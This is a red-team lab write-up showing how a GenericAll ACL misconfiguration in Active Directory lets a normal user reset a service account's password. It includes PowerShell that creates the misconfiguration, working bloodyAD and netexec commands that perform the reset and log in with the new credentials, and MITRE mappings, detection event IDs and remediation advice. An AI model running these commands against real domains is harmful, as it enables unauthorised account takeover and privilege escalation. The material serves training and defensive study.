# 04 — ACL Abuse (GenericAll → Password Reset)

#active-directory #redteam #acl #t1098 #ad-lab

## Lab Setup
- **Domain:** `lab.local`
- **DC:** `WIN-P1ME9Q5MFDR.lab.local` (`172.20.10.5`)
- **Attacker user:** `pathan` (`Password123`)
- **Target user:** `svc_sql`
- **Misconfiguration:** `pathan` has `GenericAll` over `svc_sql`

## Why it works
`GenericAll` grants full control over the target AD object, including the ability to reset the target's password without knowing the old one. In real AD, misconfigured ACLs (e.g., normal user → service account) are a common privilege escalation path.

## Step 1 — Grant / Verify GenericAll on Win Server 22 (PowerShell Admin)
```powershell
$target = Get-ADUser svc_sql
$attacker = Get-ADUser pathan
$acl = Get-Acl "AD:$($target.DistinguishedName)"
$rule = New-Object System.DirectoryServices.ActiveDirectoryAccessRule($attacker.SID, "GenericAll", "Allow")
$acl.AddAccessRule($rule)
Set-Acl -Path "AD:$($target.DistinguishedName)" -AclObject $acl
```

Verify:
```powershell
(Get-Acl "AD:$((Get-ADUser svc_sql).DistinguishedName)").Access |
  Where-Object { $_.IdentityReference -like "*pathan*" }
```
Output confirmed:
- `IdentityReference : LAB\pathan`
- `ActiveDirectoryRights : GenericAll`
- `AccessControlType : Allow`

## Step 2 — Abuse from Kali
```bash
bloodyAD -u pathan -p Password123 -d lab.local --host 172.20.10.5 set password svc_sql 'NewPass123!'
netexec smb 172.20.10.5 -u svc_sql -p 'NewPass123!'
```
Result: `svc_sql` password reset successfully → valid credentials `lab.local\svc_sql : NewPass123!`.

## MITRE ATT&CK
- **T1098** — Account Manipulation
- **T1484** — Domain Policy Modification (ACL modification)

## Telemetry (DC Security Log)
- **4724** — Password reset attempt
- **4662** — Directory Service Access (ACL read/modification)
- **4728 / 4732** — If group membership modified instead of password

## Remediation
- Audit AD ACLs for excessive rights (`GenericAll`, `WriteDacl`, `WriteOwner`) on service/high-value accounts.
- Remove unnecessary ACEs; enforce least privilege.
- Monitor Event ID 4662 and 4724 for unexpected ACL changes/password resets.
